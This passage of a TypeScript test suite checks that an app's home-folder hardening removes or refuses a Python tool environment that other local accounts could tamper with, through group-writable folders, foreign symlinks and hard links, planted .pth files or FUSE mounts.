  /* A group-writable folder whose group holds another account lets that
   * account swap what the link leads to. */
  describe('the folders a root link’s resolution passes through', () => {
    it('refuses the home for root’s link through a group-writable folder that is not sticky, whose group holds another account', async () => {
      const shared = folder(path.join(root, 'shared'), 0o775);
      linuxAccounts({ team: ['mallory'], teamGid: fs.statSync(shared).gid });
      const lib = folder(path.join(shared, 'lib'), 0o755);
      control.ownedByRoot.add(lib);
      const link = path.join(folder(path.join(home, 'build'), 0o700), 'lib64');
      fs.symlinkSync(lib, link);
      control.ownedByRoot.add(link);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    it('takes root’s link through a group-writable folder whose group only the user is in, as Ubuntu’s user-private group under a umask of 002 makes it', async () => {
      const shared = folder(path.join(root, 'shared'), 0o775);
      linuxAccounts({ teamGid: fs.statSync(shared).gid });
      const lib = folder(path.join(shared, 'lib'), 0o755);
      control.ownedByRoot.add(lib);
      const link = path.join(folder(path.join(home, 'build'), 0o700), 'lib64');
      fs.symlinkSync(lib, link);
      control.ownedByRoot.add(link);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    /* python.org's framework folders on macOS are root:admin, and an
     * administrator can already act as root. */
    it('takes root’s link to an administrator’s 0755 folder, and an administrator’s link to root’s folder, as the user’s', async () => {
      const admin = { name: 'ops', uid: process.getuid!() + 1 };
      linuxAccounts({ admins: [admin] });
      const framework = folder(path.join(root, 'framework'), 0o755);
      control.ownedByAnotherAccount.add(framework);
      const rootsLib = folder(path.join(root, 'lib'), 0o755);
      control.ownedByRoot.add(rootsLib);
      const build = folder(path.join(home, 'build'), 0o700);
      const toAdmins = path.join(build, 'python');
      fs.symlinkSync(framework, toAdmins);
      control.ownedByRoot.add(toAdmins);
      const adminsLink = path.join(build, 'lib64');
      fs.symlinkSync(rootsLib, adminsLink);
      control.linkOfAnotherAccount.add(adminsLink);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
      expect(warnings(FOREIGN_EVENT)).toEqual([]);
    });

    it('refuses the home for a link of another account’s that is not an administrator, wherever it leads', async () => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 7 }] });
      const rootsLib = folder(path.join(root, 'lib'), 0o755);
      control.ownedByRoot.add(rootsLib);
      const theirs = path.join(folder(path.join(home, 'build'), 0o700), 'lib64');
      fs.symlinkSync(rootsLib, theirs);
      control.linkOfAnotherAccount.add(theirs);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([theirs]));
    });

    it.each(EXPOSED_ON_THE_WAY)('refuses the home for root’s one-name link that leads to %s, as another account’s entry', async (_case, make) => {
      const link = path.join(folder(path.join(home, 'build'), 0o700), 'lib.py');
      fs.symlinkSync(make(), link);
      control.ownedByRoot.add(link);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')).toEqual([]);
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });
  });

  it('removes the tool environment when it holds root’s link to a file another account owns, which the sidecar would run', async () => {
    write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin']) fs.chmodSync(path.join(home, dir), 0o755);
    const theirs = write(path.join(root, 'theirs.pth'), 0o644);
    control.ownedByAnotherAccount.add(theirs);
    const link = path.join(home, 'uv', 'tools', 'cowork-server', 'zz_planted.pth');
    fs.symlinkSync(theirs, link);
    control.ownedByRoot.add(link);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
    expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'zz_planted.pth'), reason: 'another-owner' });
    expect(fs.readFileSync(theirs, 'utf8')).toBe('x');
  });

  /* A sudo run can make root's link into a folder only root may enter, such
   * as /root: what it leads to may be anything, so whether another account
   * can write it is not proven. */
  it('keeps a tool environment that holds root’s link to a target behind a folder the user can’t search, with the not-proven warning, and passes the link over', async () => {
    write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin']) fs.chmodSync(path.join(home, dir), 0o755);
    const locked = folder(path.join(root, 'locked'), 0o755);
    const behind = write(path.join(locked, 'site.pth'), 0o644);
    control.ownedByRoot.add(behind);
    fs.chmodSync(locked, 0o000);
    const link = path.join(home, 'uv', 'tools', 'cowork-server', 'zz_root.pth');
    fs.symlinkSync(behind, link);
    control.ownedByRoot.add(link);
    try {
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened', skipped: 1 });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
      expect(warnings('private_files_kept_a_tool_environment_it_could_not_read_all_of')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'zz_root.pth') });
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toEqual([]);
      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toMatchObject({ entries: [path.join('uv', 'tools', 'cowork-server', 'zz_root.pth')] });
    } finally {
      fs.chmodSync(locked, 0o755);
    }
  });

  it('removes the tool environment when it holds root’s file with a second name, which another account can make', async () => {
    write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    const second = hardLink(0o644, path.join(home, 'uv', 'tools', 'cowork-server', 'zz_planted.pth')).inside;
    for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin']) fs.chmodSync(path.join(home, dir), 0o755);
    control.ownedByRoot = new Set([second]);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
  });

  /* uv writes the sidecar's environment with the process umask, so under 002
   * an older build left it group-writable, and another account could change
   * its Python files in place. */
  it.each([
    ['a group-writable file below uv/tools', () => write(path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o664)],
    ['a group-writable folder below uv', () => folder(path.join(home, 'uv', 'bin'), 0o775)],
    ['an entry another account owns below uv/tools', () => control.ownedByAnotherAccount.add(write(path.join(home, 'uv', 'tools', 'cowork-server', 'zz_planted.pth'), 0o644))],
  ])('removes the sidecar’s tool environment once, when it holds %s, so the installer builds it again', async (_case, plant) => {
    write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    fs.symlinkSync(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), path.join(folder(path.join(home, 'uv', 'bin'), 0o755), 'cowork-server'));
    plant();
    const db = write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
    expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toHaveLength(1);
    expect(modeOf(db)).toBe(0o600);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* An earlier `sudo uv` run leaves root's own files in the environment. */
  it('keeps a tool environment that holds root’s one-name files the user can read, as root’s, not another account’s', async () => {
    const tool = write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    const rootsFile = write(path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o644);
    for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin', 'uv/tools/cowork-server/lib']) fs.chmodSync(path.join(home, dir), 0o755);
    control.ownedByRoot = new Set([rootsFile]);
    // As root's file refuses the user's chmod.
    control.failChmodFor = { entry: rootsFile, code: 'EPERM' };

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect([fs.existsSync(rootsFile), modeOf(tool)]).toEqual([true, 0o700]);
    expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toEqual([]);
  });

  it('keeps a tool environment no other account could write', async () => {
    const tool = write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
    fs.symlinkSync(tool, path.join(folder(path.join(home, 'uv', 'bin'), 0o755), 'cowork-server'));
    for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin']) fs.chmodSync(path.join(home, dir), 0o755);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(modeOf(tool)).toBe(0o700);
    expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toEqual([]);
  });

  /* The tools that list a group's members answer here: getent on Linux,
   * dscl on macOS. `group` and `primary` name the members of the group a
   * file below uv/tools has, listed and by primary group. */
  describe('the tool environment, on proven exposure only', () => {
    const user = os.userInfo().username;
    let site: string;
    let gid: number;
    beforeEach(() => {
      write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
      site = write(path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o664);
      gid = fs.statSync(site).gid;
    });

    function linuxAccounts({ listed = [], primary = [], sudo = [], fails = false }: { listed?: string[]; primary?: string[]; sudo?: string[]; fails?: boolean }): void {
      const groups = [`team:x:${gid}:${listed.join(',')}`, `sudo:x:27:${sudo.join(',')}`, 'root:x:0:'].join('\n');
      const accounts = [`root:x:0:0::/root:/bin/sh`, `${user}:x:${process.getuid!()}:${gid}::/home/${user}:/bin/sh`, ...primary.map((name, index) => `${name}:x:${2000 + index}:${gid}::/home/${name}:/bin/sh`)].join('\n');
      execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
        if (fails || !cmd.endsWith('/getent')) return cb(new Error(`not found: ${cmd}`));
        return cb(null, `${args[0] === 'group' ? groups : accounts}\n`);
      });
    }

    const DISCARDED = 'private_files_discarded_a_tool_environment_another_account_could_write';

    it('keeps a group-writable tool environment whose group only the user is in, as Ubuntu’s user-private group under a umask of 002 makes it, and walks it', async () => {
      linuxAccounts({});

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(modeOf(site)).toBe(0o600);
      expect(warnings(DISCARDED)).toEqual([]);
    });

    /* Every `uv tool install` makes uv's lock file right in its tool folder
     * with mode 0666, whatever the umask, so that every account that shares
     * the folder can take the lock, and only takes an flock on it. */
    it('keeps a tool environment where the only entry other accounts can write is uv’s own lock file, walks it, and tightens that file too', async () => {
      linuxAccounts({});
      const lock = write(path.join(home, 'uv', 'tools', '.lock'), 0o666, '');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(warnings(DISCARDED)).toEqual([]);
      expect(modeOf(lock)).toBe(0o600);
    });

    /* Another file there, or a file at the lock file's name that has a second
     * name or another owner, could be one the user runs or one another account
     * put there. */
    it.each([
      ['a lock file in the sidecar’s environment', path.join('tools', 'cowork-server', 'lib', '.lock'), 'file', 'other-write'],
      ['a lock file in the folder of its commands', path.join('bin', '.lock'), 'file', 'other-write'],
      ['another file right in uv’s tool folder', path.join('tools', '.gitignore'), 'file', 'other-write'],
      ['a folder at the lock file’s name', path.join('tools', '.lock'), 'folder', 'other-write'],
      ['a pipe at the lock file’s name', path.join('tools', '.lock'), 'pipe', 'other-write'],
      ['a lock file with a second name', path.join('tools', '.lock'), 'second-name', 'other-write'],
      ['a lock file another account owns', path.join('tools', '.lock'), 'another-owner', 'another-owner'],
    ])('removes a tool environment beside uv’s own lock file when other accounts can write %s', async (_case, name, kind, reason) => {
      linuxAccounts({});
      write(path.join(home, 'uv', 'tools', '.lock'), 0o666, '');
      const exposed = path.join(home, 'uv', name);
      if (kind === 'folder') {
        fs.rmSync(exposed);
        folder(exposed, 0o777);
      } else if (kind === 'pipe') {
        fs.rmSync(exposed);
        expect(spawnSync('mkfifo', ['-m', '666', exposed]).status).toBe(0);
      } else {
        write(exposed, 0o666, '');
      }
      if (kind === 'second-name') fs.linkSync(exposed, path.join(root, 'second-name'));
      if (kind === 'another-owner') control.ownedByAnotherAccount.add(exposed);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect(warnings(DISCARDED).map(([, , , , detail]) => detail)).toEqual([{ entry: path.join('uv', name), reason }]);
    });

    it.each([
      ['a listed member', { listed: ['mallory'] }],
      ['an account whose primary group it is', { primary: ['mallory'] }],
    ])('removes a group-writable tool environment whose group has another member, %s', async (_case, accounts) => {
      linuxAccounts(accounts);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect(warnings(DISCARDED)[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'lib', 'site.py'), reason: 'group-write' });
    });

    it('counts an administrator in the group like root, and keeps the tool environment', async () => {
      linuxAccounts({ listed: ['ops'], sudo: ['ops'] });

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect([fs.existsSync(path.join(home, 'uv')), modeOf(site)]).toEqual([true, 0o600]);
    });

    /* os.userInfo throws there, and proven exposure counts a group it can't
     * read as exposed, rather than fail the judgment at every launch. */
    it('removes a group-writable tool environment as group-unknown, rather than leave it unchecked, when the user has no entry in the account database', async () => {
      linuxAccounts({});
      accountDatabase.noUserEntry = true;

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect((warnings(DISCARDED)[0][4] as { reason: string }).reason).toBe('group-unknown');
      expect(warnings('private_files_could_not_check_a_tool_environment')).toEqual([]);
    });

    it('removes a group-writable tool environment whose group it can’t list', async () => {
      linuxAccounts({ fails: true });

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect((warnings(DISCARDED)[0][4] as { reason: string }).reason).toBe('group-unknown');
    });

    /* sssd lists a domain's accounts only when one is asked for by name, by
     * default, so on a host joined to a domain `getent passwd` shows none of
     * the domain accounts whose primary group is a local group. */
    it.each([
      ['removes', 'sss for accounts, as on a host joined to a domain', 'passwd: files sss systemd\ngroup: files sss systemd\n', true],
      ['removes', 'ldap for groups', 'passwd: files\ngroup: files [SUCCESS=merge] ldap\n', true],
      ['keeps', 'only the local files and systemd', '# sss is off\npasswd: files systemd\ngroup: files [SUCCESS=merge] systemd\nhosts: files dns\n', false],
    ])('on Linux, %s a group-writable tool environment whose group only the user is in, when the name services name %s', async (_verb, _case, conf, removed) => {
      control.nsswitch = conf;
      linuxAccounts({});

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(!removed);
      if (removed) expect((warnings(DISCARDED)[0][4] as { reason: string }).reason).toBe('group-unknown');
    });

    /* A host can keep /etc/nsswitch.conf from the user, and the file may then
     * name a directory service, so the cautious answer is that it does. */
    it('on Linux, removes a group-writable tool environment whose group only the user is in, as group-unknown, when the name services can’t be read', async () => {
      control.nsswitch = { code: 'EACCES' };
      linuxAccounts({});

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect((warnings(DISCARDED)[0][4] as { reason: string }).reason).toBe('group-unknown');
    });

    /* `group` names the group the file below uv/tools has. opendirectoryd
     * computes who is in `everyone`, every local account included, and
     * `dscl` lists none of them. A Mac bound to a directory has accounts the
     * local node doesn't list, and so does one on the automatic search
     * policy that took an LDAP server from DHCP, whose search path names it
     * though its custom path, which every case leaves local, doesn't. An
     * answer that names no node, which dscl gives with exit status 0, leaves
     * the directory unknown. */
    it.each([
      ['keeps', 'the user and an administrator', { primary: ['admin-user'] }, false],
      ['removes', 'another account', { primary: ['mallory'] }, true],
      ['removes', 'only the user, but nests another group', { nested: true }, true],
      ['removes', 'every account, as everyone does, which it can’t list', { group: 'everyone' }, true],
      ['removes', 'only the user it can list, on a Mac bound to a directory', { searchPath: 'SearchPath:\n /Local/Default\n /Active Directory/EXAMPLE/All Domains\n' }, true],
      ['removes', 'only the user it can list, on a Mac on the automatic search policy with an LDAP server from DHCP', { searchPath: 'SearchPath:\n /Local/Default\n /LDAPv3/dhcp.example.test\n' }, true],
      ['removes', 'only the user it can list, where dscl names no search path', { searchPath: 'No such key: SearchPath\n' }, true],
    ] as const)('on macOS, %s a group-writable tool environment whose group holds %s', async (_verb, _case, { primary = [], nested = false, group = 'team', searchPath = 'SearchPath: /Local/Default\n' }: { primary?: readonly string[]; nested?: boolean; group?: string; searchPath?: string }, removed) => {
      const answers: Record<string, string> = {
        '/Groups PrimaryGroupID': `${group} ${gid}\nadmin 80\n`,
        '/Groups GroupMembership': 'admin root admin-user\n',
        '/Groups NestedGroups': nested ? `${group} ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000099\n` : '',
        '/Users PrimaryGroupID': [`${user} ${gid}`, 'root 0', ...primary.map((name) => `${name} ${gid}`)].join('\n'),
        '/Users UniqueID': [`${user} ${process.getuid!()}`, 'root 0', ...primary.map((name, index) => `${name} ${3000 + index}`)].join('\n'),
        '/ SearchPath': searchPath,
        '/ CSPSearchPath': 'CSPSearchPath: /Local/Default\n',
      };
      execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
        const answer = cmd === '/usr/bin/dscl' ? answers[`${args[2]} ${args[3]}`] : undefined;
        return answer === undefined ? cb(new Error(`not found: ${cmd}`)) : cb(null, answer);
      });

      expect(await tightenHomeOnce(home, { platform: 'darwin' })).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(!removed);
      if (removed) expect((warnings(DISCARDED)[0][4] as { reason: string }).reason).toBe(primary.length > 0 ? 'group-write' : 'group-unknown');
    });

    /* A folder the user can't open, which the walk then passes over as one
     * its owner can't list. */
    it('keeps a tool environment it can’t read all of, with a warning, since whether another account can write it is not proven', async () => {
      const unread = folder(path.join(home, 'uv', 'tools', 'cowork-server', 'share'), 0o000);
      fs.chmodSync(site, 0o644);
      try {
        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened', skipped: 1 });

        expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
        expect(warnings('private_files_kept_a_tool_environment_it_could_not_read_all_of')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'share') });
      } finally {
        // The shared cleanup can't remove a folder it can't list.
        fs.chmodSync(unread, 0o755);
      }
    });

    it('keeps a tool environment on a filesystem that keeps no modes, where every entry reads as others could write it, with a warning', async () => {
      control.widenModes = true;

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
      expect(warnings(DISCARDED)).toEqual([]);
      expect(warnings(KEEPS_NO_MODES).length).toBeGreaterThan(0);
    });
  });

  /* A failed removal must leave the evidence of an open uv for the next
   * launch, and the sidecar must never start from a uv no one has judged. */
  describe('the verdict on the tool environment', () => {
    let site: string;
    beforeEach(() => {
      write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
      site = write(path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o664, 'import os');
    });
    const discardedIn = (dir: string) => fs.readdirSync(dir).filter((name) => name.startsWith('.cowork-discarded-uv-'));

    it('does not remove a replacement that arrives during the rename, even on the next launch', async () => {
      const uv = path.join(home, 'uv');
      const rename = fs.promises.rename;
      const swap = vi.spyOn(fs.promises, 'rename').mockImplementationOnce(async (source, target) => {
        fs.renameSync(uv, path.join(root, 'old-uv'));
        write(path.join(uv, 'replacement'), 0o600, 'keep');
        await rename(source, target);
      });
      try {
        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { entry: uv } });
      } finally {
        swap.mockRestore();
      }
      const [moved] = discardedIn(home);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      expect(fs.readFileSync(path.join(home, moved, 'replacement'), 'utf8')).toBe('keep');
    });

    it('moves an exposed uv out of the way in one rename, changing no mode in it, and removes what a failed removal left at a later launch', async () => {
      const rmdir = vi.spyOn(fs.promises, 'rmdir').mockRejectedValueOnce(Object.assign(new Error('EACCES: permission denied, rmdir'), { code: 'EACCES' }));
      try {
        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      } finally {
        rmdir.mockRestore();
      }

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      const [discarded] = discardedIn(home);
      expect(modeOf(path.join(home, discarded, 'tools', 'cowork-server', 'lib', 'site.py'))).toBe(0o664);
      expect(warnings('private_files_could_not_remove_a_discarded_tool_environment')).toHaveLength(1);
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
      expect(discardedIn(home)).toEqual([]);
    });

    /* What a removal left there can be a folder another account planted below
     * uv/tools that the user can't empty; the pass gave up uv for it. */
    it('never enters a uv it moved out of the way that a later launch still could not remove', async () => {
      const leftover = folder(path.join(home, '.cowork-discarded-uv-20261101T000000.000Z'), 0o755);
      const stuck = write(path.join(leftover, 'tools', 'zz_planted.pth'), 0o666);
      control.lstatFails = new Map([[stuck, 'EIO']]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      control.lstatFails = new Map();
      expect([modeOf(stuck), modeOf(leftover)]).toEqual([0o666, 0o755]);
      expect(warnings('private_files_could_not_remove_a_discarded_tool_environment')).toHaveLength(1);
    });

    /* An older build left the home open, so another account could leave an
     * entry at such a name, which the user could remove. */
    it('names another account’s file and folder at a name it gives a uv it moved out of the way, and removes neither, as any other entry of that account’s', async () => {
      const theirs = folder(path.join(home, '.cowork-discarded-uv-planted'), 0o777);
      const below = write(path.join(theirs, 'x'), 0o644);
      const theirFile = write(path.join(home, '.cowork-discarded-uv-x'), 0o666);
      const mine = write(path.join(home, '.cowork-discarded-uv-20261130T120000.000Z', 'tools', 'site.py'), 0o644);
      control.ownedByAnotherAccount = new Set([theirs, theirFile]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { entries: expect.arrayContaining([theirs, theirFile]), count: 2 } });

      expect([fs.existsSync(below), fs.existsSync(theirFile), fs.existsSync(path.dirname(path.dirname(mine)))]).toEqual([true, true, false]);
    });

    /* The pass lists the home before it moves `uv`, so it never visits the
     * name it gives it, and each later launch removes only a folder the user
     * owns at such a name. A rename keeps a folder's owner, and the fake
     * reads owners by path, so each case names the new path once the pass
     * has moved `uv`. */
    describe('another account’s uv the pass moved out of the way and could not remove', () => {
      const removalFails = () => vi.spyOn(fs.promises, 'rmdir').mockRejectedValueOnce(Object.assign(new Error('EACCES: permission denied, rmdir'), { code: 'EACCES' }));

      it('stays there, unread and named by no later pass, while the marker of the pass that moved it holds', async () => {
        control.ownedByAnotherAccount = new Set([path.join(home, 'uv')]);
        const rmdir = removalFails();
        try {
          expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
        } finally {
          rmdir.mockRestore();
        }
        const [discarded] = discardedIn(home);
        control.ownedByAnotherAccount = new Set([path.join(home, discarded)]);

        expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });

        expect(discardedIn(home)).toEqual([discarded]);
        expect(modeOf(path.join(home, discarded, 'tools', 'cowork-server', 'lib', 'site.py'))).toBe(0o664);
      });

      /* That pass records no marker when it fails, or refuses the home for
       * another entry, so the next launch lists the home again. */
      it('is named by the next pass, which refuses the home for it, when the pass that moved it recorded no marker', async () => {
        const theirFile = write(path.join(home, 'notes.md'), 0o644);
        control.ownedByAnotherAccount = new Set([path.join(home, 'uv'), theirFile]);
        const rmdir = removalFails();
        try {
          expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { entries: [theirFile], count: 1 } });
        } finally {
          rmdir.mockRestore();
        }
        const [discarded] = discardedIn(home);
        control.ownedByAnotherAccount = new Set([path.join(home, discarded), theirFile]);

        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { entries: expect.arrayContaining([theirFile, path.join(home, discarded)]), count: 2 } });

        expect(discardedIn(home)).toEqual([discarded]);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      });
    });

    /* fusermount lets any account that can write a folder mount its own
     * filesystem there, and the kernel can't move a mount top. */
    it('refuses the sidecar’s start from a uv that is the top of a FUSE mount another account made, and keeps one the user made', async () => {
      const tools = path.join(home, 'uv');
      const mountedBy = (uid: number) => `36 25 0:50 / ${tools} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${uid},group_id=${uid},allow_other\n`;
      control.mountInfo = mountedBy(process.getuid!() + 1);
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { kind: 'entry', entry: tools } });

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toEqual(new PrivateFolderError('cannot-remove-shared-folder', tools));
      expect(warnings('private_files_could_not_move_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: 'uv', reason: 'another-owner' });

      control.mountInfo = mountedBy(process.getuid!());
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
    });

    /* That account's daemon decides how a lookup of its top is answered: it
     * can say nothing is there and still serve what is below to the sidecar. */
    it('refuses the sidecar’s start from a uv that is the top of a FUSE mount another account made, without looking up uv, when its daemon answers that lookup with ENOENT', async () => {
      const tools = path.join(home, 'uv');
      control.mountInfo = `36 25 0:50 / ${tools} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
      control.lstatMissing = new Set([tools]);
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toEqual(new PrivateFolderError('cannot-remove-shared-folder', tools));
      expect(control.lstatCalls).not.toContain(tools);
      expect(warnings('private_files_could_not_move_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: 'uv', reason: 'another-owner' });

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { kind: 'entry', entry: tools } });
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    it('keeps a uv that is the top of a FUSE mount root made, as any other mount top, and reads no account directory for it', async () => {
      const tools = path.join(home, 'uv');
      control.mountInfo = `36 25 0:50 / ${tools} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs root@host:/ rw,user_id=0,group_id=0,allow_other\n`;
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(tools)).toBe(true);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
      expect(execFile).not.toHaveBeenCalled();
    });

    /* The kernel writes a decimal uid, and an administrator counts like root
     * only where the account directory can be read. */
    it.each([
      ['whose user_id is no number', () => 'abc'],
      ['that an administrator made, where the account directory can’t be read', () => {
        const admin = process.getuid!() + 2;
        linuxAccounts({ admins: [{ name: 'ops', uid: admin }] });
        control.nsswitch = 'passwd: files ldap\ngroup: files ldap\n';
        return String(admin);
      }],
    ])('refuses the sidecar’s start from a uv that is the top of a FUSE mount %s', async (_case, owner) => {
      const tools = path.join(home, 'uv');
      control.mountInfo = `36 25 0:50 / ${tools} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs x@host:/ rw,user_id=${owner()},group_id=0,allow_other\n`;
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { kind: 'entry', entry: tools } });

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toEqual(new PrivateFolderError('cannot-remove-shared-folder', tools));
    });

    /* The account that made it decides what its daemon reports there, the
     * user's uid and 0755 included. */
    it('removes a uv that holds the top of a FUSE mount another account made below it', async () => {
      const mounted = folder(path.join(home, 'uv', 'tools', 'x'), 0o755);
      control.mountInfo = `36 25 0:50 / ${mounted} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'x'), reason: 'another-owner' });
    });

    /* A mount made after the verdict read the table sits on another device,
     * as any mount does, and its daemon reports the user's own folder. */
